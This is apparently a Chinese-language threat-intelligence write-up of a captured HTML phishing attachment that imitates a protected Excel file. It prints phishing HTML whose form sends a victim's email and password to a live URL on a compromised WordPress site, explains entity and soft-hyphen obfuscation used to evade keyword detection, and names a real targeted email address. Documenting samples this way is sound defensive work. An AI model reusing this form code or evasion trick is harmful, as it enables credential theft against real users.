# [sample] Web 2024-12 软连字符 &shy; 与十进制实体拆分绕过凭据钓鱼 HTML（tmpCA68.HtM / P&shy;as&shy;sw&shy;ord 实样）

* **攻击类型**：Web 凭据钓鱼（Credential Phishing）· 离线 HTML 附件伪装受保护 Excel 文档弹窗诱导 + 软连字符（`&shy;`）与十进制 HTML 实体混合拆分混淆
* **活跃时间与地区**：首次捕获于 2024-12-10（来源池 `live_malwarebazaar`）；页面预填定向指向瑞士苏黎世律所合伙人邮箱（`urs.lustenberger@lgpartner.ch`），凭据外传脚本寄生于西班牙域名被入侵 WordPress 站点（`reciclatgestamayo.com`）；单样本文件大小 `118,823` 字节
* **涉事软件与样本**：
  * **原始交付文件名与标题**：`tmpCA68.HtM`（`<title>`：`m.s - #eufc#`）
  * **恶意家族**：`SoftHyphen-Entity-HTML-Phish`
  * **伪装品牌与界面**：Microsoft Excel（内嵌 Base64 JPEG 格式 Excel 图标，背景热链模糊文档截图）
  * **硬编码预填目标邮箱**：`urs.lustenberger@lgpartner.ch`
  * **外部背景图床**：`hxxps://i[.]gyazo[.]com/d3a1f36450ca824d55e587c68a65de6d[.]png`
  * **凭据外传端点（失陷 WordPress PHP）**：`hxxps://www[.]reciclatgestamayo[.]com/wp-includes/blocks/tag-cloud/man/bizwwi[.]php`
  * **关联父级事件**：`[事件] 伪造企业电子传真eFax通知与HTML附件本地渲染模糊扫描件诱导输入办公邮箱密码案`
  * **SHA-256**：`5102722bb679241d5097ca150e5f582892d8fb73799e1e47e6fa90027513af68`
  * **本地样本总库路径**：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SoftHyphen-Entity-HTML-Phish_5102722bb679_5102722bb679241d5097ca150e5f582892d8fb73799e1e47e6fa90027513af68.zip`；`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SoftHyphen-Entity-HTML-Phish_5102722bb679241d.htm`

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：HTML 附件投递与模糊文档背景渲染

* **行为序列与强迫交互**：
  1. 攻击者通过邮件向目标企业人员投递伪装为受保护文档的离线 HTML 附件 `tmpCA68.HtM`。
  2. 受害者双击附件在本地浏览器打开后，页面首先通过全屏 `<header>` 加载托管在 `i[.]gyazo[.]com` 的文档预览图，并对其施加 `filter: blur(2px)` 高斯模糊滤镜，制造“文档已加密、内容被遮挡等待解锁”的视觉氛围。
* **真实诱骗原话 / 界面文案**：原文未披露投递邮件正文具体话术；本地页面标签页标题显示 `"m.s - #eufc#"`。

#### 阶段 2：高仿 Excel 登录模态框弹出与交互限制

* **行为序列与强迫交互**：
  1. 页面加载时直接显示全屏半透明灰色遮罩（`.modal`，`display: block`）与居中白色登录卡片（`.modal-content`），顶部内嵌 Base64 编码的绿色 Excel 图标。
  2. 邮箱输入框 `<input id=did type=email>` 已硬编码预填受害者真实企业邮箱 `urs.lustenberger@lgpartner.ch`，减少用户填写成本并增强针对性可信度。
  3. 密码输入框 `<input id=didd type=password ... autofocus required>` 在页面打开瞬间自动获焦，同时 `<body>` 标签绑定 `oncopy="return false" oncut="return false" onpaste="return true" oncontextmenu="return false" unselectable="on"`，禁止右键检查、复制与文本选中，仅允许粘贴操作，催促受害者立即键入密码解锁文档。
* **真实诱骗原话 / 界面文案**：

> **【HTML 实体与软连字符解码后的弹窗界面文案】**
> * 顶部提示语：`"Protected from unauthorized access: Sign in with correct email credentials to view Document."`（防止未授权访问：请使用正确的邮箱凭据登录以查看文档。）
> * 邮箱输入框占位符 / 预填值：`"Enter Email "`（输入邮箱）/ `urs.lustenberger@lgpartner.ch`
> * 密码输入框占位符：`"Enter Password"`（输入密码）
> * 提交按钮文案：`"View File"`（查看文件）

![阶段 2 实景（本机实拍，SHA-256 前缀 5102722bb679）：离线浏览器打开 tmpCA68.HtM 后呈现灰色半透明遮罩与白色登录弹窗，顶部为绿色 Excel 图标，提示 "Protected from unauthorized access: Sign in with correct email credentials to view Document."，邮箱框预填 urs.lustenberger@lgpartner.ch，下方为 Enter Password 输入框及深绿色 View File 按钮](../../assets/samples/web/5102722bb679_offline_browser.png)

#### 阶段 3：凭据提交与失陷 WordPress 站点外传

* **行为序列与强迫交互**：
  1. 受害者输入办公邮箱密码并点击深绿色 `View File` 按钮后，`<form method="POST" id="myform">` 将输入的 `email` 与 `password` 字段直接 POST 提交至被入侵西班牙商业站点 WordPress 核心目录下的隐蔽 PHP 脚本 `hxxps://www[.]reciclatgestamayo[.]com/wp-includes/blocks/tag-cloud/man/bizwwi[.]php`。
  2. 攻击者借合法站点的长期域名信誉隐藏外传接口，完成办公邮箱凭据窃取。
* **真实诱骗原话 / 界面文案**：页面源码在表单上方预留了隐藏报错容器 `<p id="successMessage" style="border: 1px solid red; ... display: none;"></p>`，但本地静态源码中未写入预设报错文本。

---

### 真实样本静态逆向与代码对抗特征

* **软连字符 `&shy;`（U+00AD）与十进制 HTML 实体混合拆分混淆**：页面中的提示语、输入框占位符与按钮文案均采用十进制 ASCII 实体编码；更进一步，在敏感词 `Password` 内部穿插不可见的软连字符 `&shy;` 进行字面切割，使得浏览器视觉渲染仍为完整的 `Enter Password`，而未执行实体解码及零宽/软连字符归一化的文本特征提取无法直接匹配关键字：

```html
<p style="font-family: 'Trebuchet MS'; font-size: 14px; color: #000000;">
&#80;&#114;&#111;&#116;&#101;&#99;&#116;&#101;&#100;&#32;&#102;&#114;&#111;&#109;&#32;&#117;&#110;&#97;&#117;&#116;&#104;&#111;&#114;&#105;&#122;&#101;&#100;&#32;&#97;&#99;&#99;&#101;&#115;&#115;&#58;&#32;
<br>&#83;&#105;&#103;&#110;&#32;&#105;&#110;&#32;&#119;&#105;&#116;&#104;&#32;&#99;&#111;&#114;&#114;&#101;&#99;&#116;&#32;&#101;&#109;&#97;&#105;&#108;&#32;&#99;&#114;&#101;&#100;&#101;&#110;&#116;&#105;&#97;&#108;&#115;&#32;&#116;&#111;&#32;&#118;&#105;&#101;&#119;&#32;&#68;&#111;&#99;&#117;&#109;&#101;&#110;&#116;&#46;<br>
<form method="POST" id="myform" action="https://www.reciclatgestamayo.com/wp-includes/blocks/tag-cloud/man/bizwwi.php" >
...
<input id=did class=validate[required]  type=email size=1 value=urs.lustenberger@lgpartner.ch name=email required=""autocomplete="off"
placeholder="&#69;&#110;&#116;&#101;&#114;&#32;&#69;&#109;&#97;&#105;&#108;&#32;"  ><br>
...
<input id=didd class=validate[required] size=1 type=password name=password placeholder="&#69;&#110;&#116;&#101;&#114;&#32;P&shy;as&shy;sw&shy;ord" autofocus required=""><br>
...
<button type="submit" id="submit-btn"><b>&#86;&#105;&#101;&#119;&#32;&#70;&#105;&#108;&#101;</b></button>
</form>
```

* **前端交互锁定与内联 Base64 资产**：通过 `<body oncopy="return false" oncut="return false" onpaste="return true" oncontextmenu="return false" unselectable="on">` 阻断右键查看源码与文本选中，同时保留粘贴能力；Excel 图标直接以 `data:image/jpeg;base64,...` 内联打包（约 115 KB），确保在脱机预览时仍能完整呈现品牌图标。
* **失陷站点深层路径藏匿与图床分离**：将采集脚本 `bizwwi[.]php` 潜伏于合法 WordPress 的 `/wp-includes/blocks/tag-cloud/man/` 目录下，并将背景预览图托管于 `i[.]gyazo[.]com`，使页面静态资产与外传目标完全分离。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * 无（本篇为基于本地在野捕获实样字节级逆向的独立样本分析档案，样本来源池为 `live_malwarebazaar`）
* **真实下载样本**：
  * `MalwareBazaar` 捕获实样（`live_malwarebazaar`，`2024-12-10`）｜完整 SHA-256：`5102722bb679241d5097ca150e5f582892d8fb73799e1e47e6fa90027513af68`
  * 本地归档路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/raw_archives/SoftHyphen-Entity-HTML-Phish_5102722bb679_5102722bb679241d5097ca150e5f582892d8fb73799e1e47e6fa90027513af68.zip`
  * 本地解包载荷路径：`样本总库_All_Samples/02_密码框诱导_Credential_Phishing/Web/malicious_samples/payloads/SoftHyphen-Entity-HTML-Phish_5102722bb679241d.htm`
